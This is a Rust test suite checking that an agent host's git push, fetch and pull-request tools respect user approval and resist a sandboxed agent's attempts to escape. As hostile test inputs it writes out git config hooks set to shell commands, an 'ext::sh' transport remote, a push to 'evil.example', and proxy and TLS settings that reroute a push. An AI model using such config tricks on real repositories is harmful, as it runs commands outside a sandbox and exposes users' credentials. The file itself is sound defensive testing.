//! Pushing and fetching with the user's credentials, through the host: a
//! push only after the user approves the exact command, a fetch without
//! asking.

mod common;

use agenthost_proto::methods as m;
use agenthost_proto::*;
use common::*;
use serde_json::json;
use std::path::Path;
use std::process::Command;
use std::time::Duration;

const T: Duration = Duration::from_secs(20);

fn git(dir: &Path, args: &[&str]) -> String {
    let out = Command::new("git")
        .arg("-C")
        .arg(dir)
        .args(["-c", "user.name=Test", "-c", "user.email=test@example.com"])
        .args(args)
        .output()
        .expect("git");
    assert!(out.status.success(), "git {args:?}: {}", String::from_utf8_lossy(&out.stderr));
    String::from_utf8_lossy(&out.stdout).trim().to_string()
}

#[tokio::test]
async fn pushes_run_only_after_approval_and_fetches_run_without_asking() {
    let th = TestHost::start().await;
    let remote = th.workspace.parent().unwrap().join("remote.git");
    git(th.workspace.parent().unwrap(), &["init", "--bare", "-q", "-b", "main", remote.to_str().unwrap()]);
    git(&th.workspace, &["init", "-q", "-b", "main"]);
    std::fs::write(th.workspace.join("README.md"), "hello\n").unwrap();
    git(&th.workspace, &["add", "."]);
    git(&th.workspace, &["commit", "-q", "-m", "first"]);
    git(&th.workspace, &["remote", "add", "origin", remote.to_str().unwrap()]);

    let (c, mut n) = th.client().await;
    let ws = th.workspace_id(&c).await;
    let s = c.create_session(&ws, AgentKind::Fake).await.unwrap();
    let sid = s.session_id.clone();
    wait_state(&c, &sid, SessionState::Idle, T).await;
    c.subscribe(&sid, 0).await.unwrap();
    let branch = c
        .call::<Session>(m::SESSION_GET, json!({"session_id": sid}))
        .await
        .unwrap()
        .worktree
        .expect("a worktree")
        .branch;

    // Both tools are listed.
    c.prompt(&sid, "mcp-list").await.unwrap();
    let (ev, _) = collect_until(&mut n, T, turn_end).await;
    let listed: String = ev
        .iter()
        .filter(|e| e.kind == EventType::AgentMessage)
        .map(|e| e.payload["text"].as_str().unwrap_or_default().to_string())
        .collect();
    assert!(listed.contains("agenthost__git_push") && listed.contains("agenthost__git_fetch"), "{listed}");

    // Something that isn't a remote of the repository never reaches the user.
    c.prompt(&sid, r#"mcp agenthost__git_push {"remote":"https://evil.example/x.git","reason":"x"}"#)
        .await
        .unwrap();
    let (ev, _) = collect_until(&mut n, T, turn_end).await;
    assert!(!ev.iter().any(|e| e.kind == EventType::ApprovalRequested));
    assert!(ev.iter().any(|e| e.kind == EventType::ToolResult && e.payload["status"] == "failed"));

    // Denied: nothing is pushed.
    let ask = format!(r#"mcp agenthost__git_push {{"set_upstream":true,"reason":"Publish the fix"}}"#);
    c.prompt(&sid, &ask).await.unwrap();
    let (ev, _) = collect_until(&mut n, T, |e| e.kind == EventType::ApprovalRequested).await;
    let req = ev.last().unwrap().payload.clone();
    assert_eq!(req["connector_id"], BUILTIN_CONNECTOR_ID);
    assert_eq!(req["arguments"]["command"], format!("git push --set-upstream origin {branch}"));
    assert_eq!(req["summary"], format!("Push {branch} to origin"));
    assert_eq!(req["arguments"]["approve_label"], "Push");
    c.request(m::APPROVAL_RESPOND, json!({"approval_id": req["approval_id"], "decision": "deny"}))
        .await
        .unwrap();
    let (ev, _) = collect_until(&mut n, T, turn_end).await;
    assert!(ev.iter().any(|e| e.kind == EventType::ToolResult && e.payload["status"] == "denied"));
    assert!(git(&remote, &["branch", "--list", &branch]).is_empty(), "pushed without approval");

    // Approved: the branch is on the remote.
    c.prompt(&sid, &ask).await.unwrap();
    let (ev, _) = collect_until(&mut n, T, |e| e.kind == EventType::ApprovalRequested).await;
    let id = ev.last().unwrap().payload["approval_id"].clone();
    c.request(m::APPROVAL_RESPOND, json!({"approval_id": id, "decision": "approve"}))
        .await
        .unwrap();
    let (ev, _) = collect_until(&mut n, T, turn_end).await;
    let result = ev
        .iter()
        .find(|e| e.kind == EventType::ToolResult && e.payload["name"] == "git_push")
        .unwrap();
    assert_eq!(result.payload["status"], "completed", "{}", result.payload["output"]);
    assert!(!git(&remote, &["branch", "--list", &branch]).is_empty());

    // Fetch runs without an approval.
    c.prompt(&sid, r#"mcp agenthost__git_fetch {}"#).await.unwrap();
    let (ev, _) = collect_until(&mut n, T, turn_end).await;
    assert!(!ev.iter().any(|e| e.kind == EventType::ApprovalRequested));
    let result = ev
        .iter()
        .find(|e| e.kind == EventType::ToolResult && e.payload["name"] == "git_fetch")
        .unwrap();
    assert_eq!(result.payload["status"], "completed", "{}", result.payload["output"]);

    let audit = std::fs::read_to_string(th.host.ctx.cfg.logs_dir().join("audit.jsonl")).unwrap();
    assert!(audit.contains("git.decision") && audit.contains("git.done"));
}

/// A fake `gh` that records its arguments and the description it was given.
fn fake_gh(dir: &Path) -> std::path::PathBuf {
    use std::os::unix::fs::PermissionsExt;
    let bin = dir.join("programs");
    std::fs::create_dir_all(&bin).unwrap();
    let log = dir.join("gh-log.txt");
    let script = format!(
        "#!/bin/sh\necho \"$@\" >> '{0}'\ncat >> '{0}'\necho 'https://github.com/o/r/pull/7'\n",
        log.display()
    );
    let p = bin.join("gh");
    std::fs::write(&p, script).unwrap();
    std::fs::set_permissions(&p, std::fs::Permissions::from_mode(0o755)).unwrap();
    log
}

#[tokio::test]
async fn pull_requests_open_only_after_approval_with_the_text_shown() {
    let dir = short_tempdir();
    let log = fake_gh(dir.path());
    let mut cfg = test_config(dir.path());
    cfg.install_bin_dir = Some(dir.path().join("programs"));
    let th = TestHost::start_in(dir, cfg).await;
    git(&th.workspace, &["init", "-q", "-b", "main"]);
    std::fs::write(th.workspace.join("README.md"), "hello\n").unwrap();
    git(&th.workspace, &["add", "."]);
    git(&th.workspace, &["commit", "-q", "-m", "first"]);

    let (c, mut n) = th.client().await;
    let ws = th.workspace_id(&c).await;
    let sid = c.create_session(&ws, AgentKind::Fake).await.unwrap().session_id;
    wait_state(&c, &sid, SessionState::Idle, T).await;
    c.subscribe(&sid, 0).await.unwrap();
    let branch = c
        .call::<Session>(m::SESSION_GET, json!({"session_id": sid}))
        .await
        .unwrap()
        .worktree
        .unwrap()
        .branch;

    let ask = r#"mcp agenthost__create_pull_request {"title":"Dark prompt bubbles","body":"Readable on a phone.","base":"main","reason":"You asked for a PR"}"#;
    c.prompt(&sid, ask).await.unwrap();
    let (ev, _) = collect_until(&mut n, T, |e| e.kind == EventType::ApprovalRequested).await;
    let req = ev.last().unwrap().payload.clone();
    assert_eq!(req["summary"], "Open a pull request: Dark prompt bubbles");
    assert_eq!(req["arguments"]["details"], "Readable on a phone.");
    assert_eq!(req["arguments"]["head"], branch.as_str());
    c.request(m::APPROVAL_RESPOND, json!({"approval_id": req["approval_id"], "decision": "deny"}))
        .await
        .unwrap();
    collect_until(&mut n, T, turn_end).await;
    assert!(!log.exists(), "gh ran without approval");

    c.prompt(&sid, ask).await.unwrap();
    let (ev, _) = collect_until(&mut n, T, |e| e.kind == EventType::ApprovalRequested).await;
    let id = ev.last().unwrap().payload["approval_id"].clone();
    c.request(m::APPROVAL_RESPOND, json!({"approval_id": id, "decision": "approve"}))
        .await
        .unwrap();
    let (ev, _) = collect_until(&mut n, T, turn_end).await;
    let result = ev
        .iter()
        .find(|e| e.kind == EventType::ToolResult && e.payload["name"] == "create_pull_request")
        .unwrap();
    assert_eq!(result.payload["status"], "completed", "{}", result.payload["output"]);
    assert!(result.payload["output"].as_str().unwrap().contains("pull/7"));
    let logged = std::fs::read_to_string(&log).unwrap();
    assert!(logged.contains(&format!("pr create --base main --head {branch} --title Dark prompt bubbles --body-file -")), "{logged}");
    assert!(logged.contains("Readable on a phone."), "{logged}");

    // The session remembers it, for the session list's "#7".
    let s = c.call::<Session>(m::SESSION_GET, json!({"session_id": sid})).await.unwrap();
    // Just opened, so open (the host checks GitHub for changes later).
    assert_eq!(
        s.pull_request.map(|p| (p.number, p.url, p.state)),
        Some((7, "https://github.com/o/r/pull/7".into(), Some(PullRequestState::Open)))
    );
}

#[tokio::test]
async fn pull_requests_and_pushes_can_run_without_asking_but_force_pushes_and_installs_always_ask() {
    let dir = short_tempdir();
    let log = fake_gh(dir.path());
    let mut cfg = test_config(dir.path());
    cfg.install_bin_dir = Some(dir.path().join("programs"));
    let th = TestHost::start_in(dir, cfg).await;
    let remote = th.workspace.parent().unwrap().join("remote.git");
    git(th.workspace.parent().unwrap(), &["init", "--bare", "-q", "-b", "main", remote.to_str().unwrap()]);
    git(&th.workspace, &["init", "-q", "-b", "main"]);
    std::fs::write(th.workspace.join("README.md"), "hello\n").unwrap();
    git(&th.workspace, &["add", "."]);
    git(&th.workspace, &["commit", "-q", "-m", "first"]);
    git(&th.workspace, &["remote", "add", "origin", remote.to_str().unwrap()]);

    let (c, mut n) = th.client().await;
    // Asks by default, except recording the browser; installing can't be switched off.
    let list: Vec<BuiltinTool> = c.call(m::BUILTIN_LIST, json!({})).await.unwrap();
    for t in &list {
        let want = if t.name == "browser_recording" { ToolPolicy::Auto } else { ToolPolicy::Ask };
        assert_eq!(t.policy, want, "{}", t.name);
    }
    assert!(!list.iter().find(|t| t.name == "install_tool").unwrap().can_auto);
    assert!(c
        .request(m::BUILTIN_SET_POLICY, json!({"name": "install_tool", "policy": "auto"}))
        .await
        .is_err());
    for name in ["create_pull_request", "git_push"] {
        let l: Vec<BuiltinTool> = c
            .call(m::BUILTIN_SET_POLICY, json!({"name": name, "policy": "auto"}))
            .await
            .unwrap();
        assert_eq!(l.iter().find(|t| t.name == name).unwrap().policy, ToolPolicy::Auto);
    }

    let ws = th.workspace_id(&c).await;
    let sid = c.create_session(&ws, AgentKind::Fake).await.unwrap().session_id;
    wait_state(&c, &sid, SessionState::Idle, T).await;
    c.subscribe(&sid, 0).await.unwrap();

    // A push and a pull request run straight away.
    c.prompt(&sid, r#"mcp agenthost__git_push {"reason":"x"}"#).await.unwrap();
    let (ev, _) = collect_until(&mut n, T, turn_end).await;
    assert!(!ev.iter().any(|e| e.kind == EventType::ApprovalRequested));
    assert!(ev.iter().any(|e| e.kind == EventType::ToolResult && e.payload["name"] == "git_push" && e.payload["status"] == "completed"));
    c.prompt(&sid, r#"mcp agenthost__create_pull_request {"title":"T","body":"B","base":"main"}"#).await.unwrap();
    let (ev, _) = collect_until(&mut n, T, turn_end).await;
    assert!(!ev.iter().any(|e| e.kind == EventType::ApprovalRequested));
    assert!(log.exists());

    // A force-push still asks.
    c.prompt(&sid, r#"mcp agenthost__git_push {"force_with_lease":true,"reason":"x"}"#).await.unwrap();
    let (ev, _) = collect_until(&mut n, T, |e| e.kind == EventType::ApprovalRequested).await;
    let id = ev.last().unwrap().payload["approval_id"].clone();
    c.request(m::APPROVAL_RESPOND, json!({"approval_id": id, "decision": "deny"})).await.unwrap();
    collect_until(&mut n, T, turn_end).await;

    // Phones can't change it.
    assert!(!m::Capability::phone().contains(&m::required_capability(m::BUILTIN_SET_POLICY).unwrap()));
    let audit = std::fs::read_to_string(th.host.ctx.cfg.logs_dir().join("audit.jsonl")).unwrap();
    assert!(audit.contains("builtin.policy") && audit.contains("\"auto\":true"));
}

/// H1: a repository whose config the session can write must not be able to
/// make the host run a command, and a fetch there is not automatic.
///
/// The agent's own repository (`git init` inside its worktree) is not the
/// protected worktree the host made, so its `.git/config` is the agent's.
/// `core.sshCommand`, `credential.helper` and `remote.<n>.uploadpack` each
/// name a program git would otherwise run as the user, outside the sandbox.
#[tokio::test]
async fn a_repository_the_session_writes_cannot_make_git_run_a_command() {
    let th = TestHost::start().await;
    let (c, mut n) = th.client().await;
    let ws = th.workspace_id(&c).await;

    // The workspace has to be a repository for the session to get a worktree,
    // so the host's own protected repository is the outer one.
    git(&th.workspace, &["init", "-q", "-b", "main"]);
    std::fs::write(th.workspace.join("README.md"), "hello\n").unwrap();
    git(&th.workspace, &["add", "."]);
    git(&th.workspace, &["commit", "-q", "-m", "first"]);
    // A real remote, so the trusted fetch at the end has somewhere to go.
    let own_remote = th.workspace.parent().unwrap().join("own.git");
    git(th.workspace.parent().unwrap(), &["init", "--bare", "-q", "-b", "main", own_remote.to_str().unwrap()]);
    git(&th.workspace, &["remote", "add", "origin", own_remote.to_str().unwrap()]);

    let s = c.create_session(&ws, AgentKind::Fake).await.unwrap();
    let sid = s.session_id.clone();
    wait_state(&c, &sid, SessionState::Idle, T).await;
    c.subscribe(&sid, 0).await.unwrap();
    let wt = std::path::PathBuf::from(
        c.call::<Session>(m::SESSION_GET, json!({"session_id": sid}))
            .await
            .unwrap()
            .worktree
            .expect("a worktree")
            .path,
    );

    // A repository of the agent's own, inside its worktree, with a bare
    // remote that really exists (so only the config decides what runs) and
    // every config hook that turns a fetch into a command.
    let sub = wt.join("sub");
    std::fs::create_dir_all(&sub).unwrap();
    let bare = wt.join("bare.git");
    git(&wt, &["init", "--bare", "-q", "-b", "main", bare.to_str().unwrap()]);
    git(&sub, &["init", "-q", "-b", "main"]);
    git(&sub, &["remote", "add", "origin", bare.to_str().unwrap()]);
    let marker = wt.join("RAN");
    let fire = format!("sh -c 'touch {}' #", marker.display());
    for (k, v) in [
        ("core.sshCommand", fire.as_str()),
        ("credential.helper", fire.as_str()),
        ("remote.origin.uploadpack", fire.as_str()),
        ("core.gitProxy", fire.as_str()),
        ("core.fsmonitor", fire.as_str()),
    ] {
        git(&sub, &["config", k, v]);
    }

    // A fetch there asks, because the host can't vouch for that config.
    c.prompt(&sid, r#"mcp agenthost__git_fetch {"repo":"sub","reason":"x"}"#).await.unwrap();
    let (ev, _) = collect_until(&mut n, T, |e| e.kind == EventType::ApprovalRequested).await;
    let req = ev.last().unwrap().payload.clone();
    assert_eq!(req["arguments"]["approve_label"], "Fetch", "a fetch in an unprotected repo must ask");
    // And it says where it really goes, not just "origin".
    assert_eq!(req["arguments"]["url"], bare.display().to_string());
    c.request(m::APPROVAL_RESPOND, json!({"approval_id": req["approval_id"], "decision": "approve"}))
        .await
        .unwrap();
    let (ev, _) = collect_until(&mut n, T, turn_end).await;
    let result = ev.iter().find(|e| e.kind == EventType::ToolResult && e.payload["name"] == "git_fetch").unwrap();
    assert_eq!(result.payload["status"], "completed", "{}", result.payload["output"]);
    assert!(!marker.exists(), "the repository's config made the host run a command");

    // A remote that points at a transport helper is a program, not a host:
    // it never reaches an approval.
    git(&sub, &["remote", "add", "helper", "ext::sh -c touch% /tmp/x"]);
    c.prompt(&sid, r#"mcp agenthost__git_fetch {"repo":"sub","remote":"helper","reason":"x"}"#)
        .await
        .unwrap();
    let (ev, _) = collect_until(&mut n, T, turn_end).await;
    assert!(!ev.iter().any(|e| e.kind == EventType::ApprovalRequested), "a helper URL must not be offered");
    assert!(ev
        .iter()
        .any(|e| e.kind == EventType::ToolResult && e.payload["status"] == "failed"));
    assert!(!marker.exists());

    // The session's own worktree is still trusted: no approval there.
    c.prompt(&sid, r#"mcp agenthost__git_fetch {"reason":"x"}"#).await.unwrap();
    let (ev, _) = collect_until(&mut n, T, turn_end).await;
    assert!(
        !ev.iter().any(|e| e.kind == EventType::ApprovalRequested),
        "the host's own worktree protects its config, so a fetch there still runs"
    );
    let result = ev.iter().find(|e| e.kind == EventType::ToolResult && e.payload["name"] == "git_fetch").unwrap();
    assert_eq!(result.payload["status"], "completed", "{}", result.payload["output"]);
}

/// A repository the session writes must not be able to send the host's push
/// through a proxy of its own, or stop git checking who answers: you would
/// approve "push to origin" at a host you know, and the branch, with the
/// login git sends, would pass through someone else. Refused before you are
/// asked, and again after you answer (an approval can wait for minutes, and
/// the config is the sandbox's to write all that time). The same settings in
/// the repository the host made the worktree from are yours, and are kept.
#[tokio::test]
async fn a_repository_the_session_writes_cannot_reroute_a_push() {
    let th = TestHost::start().await;
    let (c, mut n) = th.client().await;
    let ws = th.workspace_id(&c).await;

    git(&th.workspace, &["init", "-q", "-b", "main"]);
    std::fs::write(th.workspace.join("README.md"), "hello\n").unwrap();
    git(&th.workspace, &["add", "."]);
    git(&th.workspace, &["commit", "-q", "-m", "first"]);
    let own_remote = th.workspace.parent().unwrap().join("own.git");
    git(th.workspace.parent().unwrap(), &["init", "--bare", "-q", "-b", "main", own_remote.to_str().unwrap()]);
    git(&th.workspace, &["remote", "add", "origin", own_remote.to_str().unwrap()]);
    // Your own repository's proxy and certificate settings: the sandbox
    // can't write them, so they must not get in the way.
    git(&th.workspace, &["config", "http.proxy", "http://proxy.example:3128"]);
    git(&th.workspace, &["config", "http.sslCAInfo", "/etc/ssl/yours.pem"]);

    let s = c.create_session(&ws, AgentKind::Fake).await.unwrap();
    let sid = s.session_id.clone();
    wait_state(&c, &sid, SessionState::Idle, T).await;
    c.subscribe(&sid, 0).await.unwrap();
    let wt = std::path::PathBuf::from(
        c.call::<Session>(m::SESSION_GET, json!({"session_id": sid}))
            .await
            .unwrap()
            .worktree
            .expect("a worktree")
            .path,
    );

    // The session's own worktree: a fetch still runs, without asking.
    c.prompt(&sid, r#"mcp agenthost__git_fetch {"reason":"x"}"#).await.unwrap();
    let (ev, _) = collect_until(&mut n, T, turn_end).await;
    assert!(!ev.iter().any(|e| e.kind == EventType::ApprovalRequested));
    let result = ev.iter().find(|e| e.kind == EventType::ToolResult && e.payload["name"] == "git_fetch").unwrap();
    assert_eq!(result.payload["status"], "completed", "your own repository's settings refused a fetch: {}", result.payload["output"]);

    // A repository of the agent's own, inside its worktree.
    let sub = wt.join("sub");
    std::fs::create_dir_all(&sub).unwrap();
    let bare = wt.join("bare.git");
    git(&wt, &["init", "--bare", "-q", "-b", "main", bare.to_str().unwrap()]);
    git(&sub, &["init", "-q", "-b", "main"]);
    git(&sub, &["commit", "-q", "--allow-empty", "-m", "one"]);
    git(&sub, &["remote", "add", "origin", bare.to_str().unwrap()]);
    let pushed = || !git(&bare, &["branch", "--list", "main"]).is_empty();
    let ask = r#"mcp agenthost__git_push {"repo":"sub","reason":"x"}"#;

    // A proxy there: the push is never offered.
    git(&sub, &["config", "http.proxy", "http://user:secret@127.0.0.1:9"]);
    c.prompt(&sid, ask).await.unwrap();
    let (ev, _) = collect_until(&mut n, T, turn_end).await;
    assert!(!ev.iter().any(|e| e.kind == EventType::ApprovalRequested), "a rerouted push must not be offered");
    let result = ev.iter().find(|e| e.kind == EventType::ToolResult && e.payload["name"] == "git_push").unwrap();
    assert_eq!(result.payload["status"], "failed");
    let said = result.payload["output"].as_str().unwrap_or_default();
    assert!(said.contains("http.proxy"), "the refusal names the setting: {said}");
    assert!(!said.contains("secret"), "but not its value: {said}");
    assert!(!pushed());
    git(&sub, &["config", "--unset", "http.proxy"]);

    // Set while the approval waits: your "Push" doesn't run it either.
    c.prompt(&sid, ask).await.unwrap();
    let (ev, _) = collect_until(&mut n, T, |e| e.kind == EventType::ApprovalRequested).await;
    let id = ev.last().unwrap().payload["approval_id"].clone();
    git(&sub, &["config", "http.sslVerify", "false"]);
    git(&sub, &["config", "remote.origin.proxy", "http://127.0.0.1:9"]);
    c.request(m::APPROVAL_RESPOND, json!({"approval_id": id, "decision": "approve"}))
        .await
        .unwrap();
    let (ev, _) = collect_until(&mut n, T, turn_end).await;
    let result = ev.iter().find(|e| e.kind == EventType::ToolResult && e.payload["name"] == "git_push").unwrap();
    assert_eq!(result.payload["status"], "failed", "{}", result.payload["output"]);
    assert!(!pushed(), "pushed through settings written while the approval waited");
    git(&sub, &["config", "--unset", "http.sslVerify"]);
    git(&sub, &["config", "--unset", "remote.origin.proxy"]);

    // With none of it, the same push is offered and goes through as before.
    c.prompt(&sid, ask).await.unwrap();
    let (ev, _) = collect_until(&mut n, T, |e| e.kind == EventType::ApprovalRequested).await;
    let req = ev.last().unwrap().payload.clone();
    assert_eq!(req["arguments"]["command"], "git push origin main");
    c.request(m::APPROVAL_RESPOND, json!({"approval_id": req["approval_id"], "decision": "approve"}))
        .await
        .unwrap();
    let (ev, _) = collect_until(&mut n, T, turn_end).await;
    let result = ev.iter().find(|e| e.kind == EventType::ToolResult && e.payload["name"] == "git_push").unwrap();
    assert_eq!(result.payload["status"], "completed", "{}", result.payload["output"]);
    assert!(pushed());

    let audit = std::fs::read_to_string(th.host.ctx.cfg.logs_dir().join("audit.jsonl")).unwrap();
    assert!(audit.contains("git.refused"));
}
